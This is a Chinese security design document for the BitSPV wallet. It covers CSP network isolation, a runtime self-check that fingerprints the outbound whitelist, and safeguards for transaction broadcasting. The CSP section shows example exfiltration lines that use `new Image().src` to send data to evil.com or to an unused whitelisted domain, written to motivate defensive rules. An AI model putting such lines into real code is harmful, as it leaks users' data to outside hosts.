# 安全设计

本文说明 BitSPV 的安全分层，以及内置的**运行时安全自检**工具。

---

## 安全分层总览

| 层 | 作用 | 详见 |
|---|---|---|
| 私钥本地化 + 密码加密 | 私钥只在浏览器解密、本地签名；即使本地存储泄露，攻击者仍需破解密码才能拿到私钥（强度取决于密码，见 pin-security.md） | [pin-security.md](./pin-security.md) |
| CSP 网络隔离 | 即使页面被注入脚本，也**无法把数据发到白名单之外的域名**（前提：白名单里每个域名都有真实用途，见下） | 本文件 §CSP 网络隔离 |
| 运行时安全自检 | 把「当前页面到底允许访问哪些域名」显式呈现出来，并可检测变化 | 本文件 §运行时安全自检 |
| 空隔签名 / 离线版 | 冷端保管私钥，热端只做观察，扫码签名 | [air-gap-signing.md](./air-gap-signing.md) |
| 广播分层 | 已上链的判决权在本地：上游解析回归最多丢掉状态装饰，绝不把已上链交易判成失败 | 本文件 §广播可靠性 |

---

## CSP 网络隔离

项目在 `index.html` 通过 `<meta http-equiv="Content-Security-Policy">` 配置 CSP，对网络侧攻击形成独立防护层。

**核心思路**：钱包最怕的是「数据外传」。`connect-src` 是这条防线的主开关——`fetch` / `XMLHttpRequest` 只能访问白名单内的域名，其余一律被浏览器拦截；`img-src` 同样受限，堵死 `new Image().src = 'https://evil.com/?d=...'` 这类旁路。

**关键指令**

```
default-src 'self'
script-src  'self' https://www.google-analytics.com https://www.googletagmanager.com 'sha256-...'
connect-src 'self' https://223.5.5.5 https://dns.google ... （出站白名单）
img-src     'self' data:
require-trusted-types-for 'script'
```

**白名单纪律**：`img-src` / `connect-src` 里每个域名都必须有对应的真实调用点。**任何用不上的来源就是一条现成的外传通道** —— `new Image().src = 'https://<白名单域名>/?d=' + data` 不会被 CSP 拦。这里曾经列着一个从未被使用的 `api.qrserver.com`，就是这种冗余（已删除）。

**剩余风险**（已知、未消除）：

- CSP 用 `<meta>` 而非 HTTP 响应头，无法设置 `frame-ancestors`（点击劫持需服务器补充响应头；应用侧用运行时自检做提示）。
- `script-src` 信任了 `googletagmanager.com`，GTM 可动态加载任意脚本，是潜在供应链入口。
- `require-trusted-types-for 'script'` 只做到「sink 类型化」：`src/main.jsx` 注册的 `default` policy 是**直通**实现（原样返回字符串），因此它不构成对注入的额外缓解。真正的隔离来自 `script-src` 与 `connect-src`。
- CSP 挡不住物理接触设备后直接读 `localStorage`。

---

## 运行时安全自检

右下角日志台（Console）内置的诊断工具。它把「安全设施的当前实际状态」翻译成人能看懂的结论。

### 面向谁

- **普通用户**：一个**便利化的工具**。打开 Console 点一下，看到「无风险项 / x 项需关注」即可判断当前环境是否正常，不需要懂 CSP。
- **专业用户**：一个**可自行核对的清单**。出站域名、脚本域名、白名单指纹都摆在明面上，可以拿去和开源仓库、历史版本逐条比对。

### 入口

- **页面加载时自动跑一次**（摘要进日志台，日志台默认收起，不会打扰）。
- 右下角 **Console → 🛡 盾牌按钮**：手动重跑。
- **📋 复制按钮**：把完整诊断报告写入剪贴板，便于反馈问题。

### 检查项

| 检查 | 说明 |
|---|---|
| 安全上下文 | 是否 HTTPS / localhost（钱包的 WebCrypto 依赖它） |
| WebCrypto 可用 | `crypto.subtle` 是否存在（签名/加密的底座） |
| 未被 iframe 嵌套 | 防点击劫持 |
| CSP 策略存在 | 能否读到 CSP meta |
| `default-src 'self'` | 默认收紧 |
| **CSP 出站白名单 (connect-src)** | 逐个列出允许外联的域名 + 指纹 + 与预期比对 |
| **CSP 脚本白名单 (script-src)** | 允许执行的脚本来源 |
| CSP 来源异常 | punycode(`xn--`) / 裸 IP / 非 https / 全通配 |
| `unsafe-inline` / `unsafe-eval` | script-src 是否被放宽 |
| Trusted Types | 是否强制 `require-trusted-types-for 'script'` |
| 外部脚本 SRI | 外部 `<script>` 是否带 Subresource Integrity（已被 CSP 信任的算通过） |
| 内联脚本哈希 | 页面内联脚本是否与 CSP 里的 `sha256-…` 一致（**仅生产构建**） |

**输出默认很安静**：通过项折叠成 `x/y 通过`，只有问题项单独列出。

### CSP 出站白名单与指纹（核心）

这是整个工具的重点：**当前页面到底允许把数据发到哪些域名。**

- **实时解析**：直接读页面真实的 CSP meta，解析、归一化后得到出站域名清单——不是写死的。
- **指纹**：把出站域名排序后做 SHA-256，取前 24 位十六进制，例如
  `sha256:396268627e1501a19d0bd4d9`。**任何域名增删都会让指纹改变。**
- **与预期比对**：和构建时内嵌的基准（`src/security/expectedCsp.js`）比对，报出「新增未预期来源」和「较预期减少」。

### 信任模型与边界（重要）

- 页面能读到的，只是**「本站自己声明的 CSP」**。恶意作者可以自述一套宽松策略。
- 所以自检的价值是**透明化 + 变化可检测**，**不是绝对保证**。
- 真正的信任锚是：**开源仓库 + 你把指纹 pin 住**。
- 它是「检查那一刻的快照」，不是持续监控；发新版本后需刷新页面才会体现新清单。

### 如何解读

- `✅ 无风险项`：当前页面声明与实际环境均正常。
- `⚠️ x 项需关注`：下方逐条给出。常见可行动项只有两类——
  - **新增未预期来源**：出站白名单多了你没见过的域名 → 重点看，值得核对。
  - **CSP 被放宽 / 缺少关键指令**：防护强度下降。
- `ℹ️ CSP 备注`：punycode、裸 IP 这类「已知但值得留意」的来源，本身就写在预期白名单里，只是提示你它们存在。

### 给专业用户：如何 pin 指纹

1. 打开 Console → 复制诊断报告，拿到 `出站白名单指纹 sha256:…`。
2. 把它记进 changelog / issue / 自己的笔记。
3. 下次部署或换版本时再取一次，**指纹不一致 = 出站范围变了**，再对照仓库 diff 确认改了什么。

---

## 广播可靠性：已上链的判决权归本地

广播是钱包唯一会**直接烧钱**的动作：把「没成功」判错，用户就会重试并付第二次费。2026-12 已经踩过一次——`@bsv/sdk` 2.8.x 把 ARC 成功响应里的 `"competingTxs": null` 判成非法响应，交易其实已经上链，钱包却报失败。

结论：**广播是否成功，不以「上游响应能解析」为准**。txid 在本地算，链上存在性才是最终依据；上游（SDK / ARC）的解析回归最多让我们丢掉状态装饰，不能让我们丢掉票据。

### 三层结构

```
tx.broadcast()  ── 主通道：SDK 默认 ARC（arc.gorillapool.io）
       │            输入带 sourceTransaction 时 SDK 自动走 EF 提交
       │            成功 → 解析 message 首词 → pending / seen / mined
       │
   报错 / 15s 超时
       ▼
  本地 txid + 查链上是否存在（mempool 里也算）
       │
   ┌───┴────┐
 存在      查不到 / 查询本身失败
   │          │
按成功返回   WoC 直连重播（同一份 hex → 同一 txid，幂等）
```

### 判定规则

| 情况 | 判定 | 说明 |
|---|---|---|
| 主通道 `status: success` | 成功 | 返回**本地** txid；`broadcastStatus` 只是装饰，解析不出就省略 |
| 主通道报错 / 超时 + 链上存在 | 成功 | 历史事故防线：报错 ≠ 没上链 |
| 主通道报错 / 超时 + 查不到 | 兜底一次 | 查不到按「不确定」处理，继续兜底而不是判失败 |
| 兜底报 `already in the mempool` / `txn-already-known` | 成功 | 交易早被接受，只是我们发现得晚 |
| 兜底报 `txn-mempool-conflict` 等 | 失败 | 真失败，向上抛 |
| 广播成功后记账 / Paymail 通知失败 | 成功 | 钱已经上链，后续步骤不能把结果改判 |

### 边界与约束

- 兜底重播的是**同一份签名字节**，txid 不变，所以重播幂等、不会双花；换成另一笔交易重播才会。
- 超时只停止等待，不 abort 底层请求：ARC 可能晚些才收下，护栏随后仍能查到。
- 15 秒等待期间界面显示「正在确认广播…」，而不是「正在准备交易」。
- 气隙回程只有 txHex、输入没有 `sourceTransaction`，SDK 自动以裸 hex 提交，不重建 EF。
- 护栏查询复用 provider 池（Banana → WoC → Bitails）；查询失败只降级为「查不到」，不阻断发送。

### 代码与测试

| 位置 | 作用 |
|---|---|
| `src/utils/broadcast.js` | 唯一实现 `broadcastWithGuard`；`processRefund`（热钱包）与 `broadcastSignedTx`（气隙回程）都走它，不要各写一份 |
| `test/broadcast.test.js` | 按失败路径逐条钉住上面的判定规则（成功、护栏命中、兜底、超时、迟到 reject、兜底也报错） |
| `test/sdk-broadcast-contract.test.js` | 用假 HTTP 客户端驱动 SDK 的 ARC broadcaster，锁住 `status` / `txid` / `message` 三个字段（`competingTxs: null` 那条就是当年的 P0）。**升 `@bsv/sdk` 必跑** |

**未覆盖**：真链集成（ARC / WoC 的真实行为与传播延迟）、浏览器 E2E、护栏命中的线上监控。这三块仍需发布前小额 smoke 与人工观察。

---

## 代码位置（CSP 与运行时自检）

| 文件 | 职责 |
|---|---|
| `index.html` | CSP 策略本体 |
| `src/utils/runtimeDiagnostics.js` | 自检逻辑：解析 CSP、归一化、指纹、异常、SRI、内联哈希、报告 |
| `src/security/expectedCsp.js` | 预期白名单基准（构建时内嵌） |
| `src/contexts/LogContext.jsx` | 页面加载时自动触发一次自检 |
| `src/components/DebugConsole.jsx` | 日志台 UI、手动自检与复制报告按钮 |

> 说明：`expectedCsp.js` 随应用一起打包，因此它只能检测「相对已知良好版本的漂移」，防不了「作者同时改页面和基准」的纯恶意场景。这也是为什么指纹 + 开源仓库比对仍然必要。
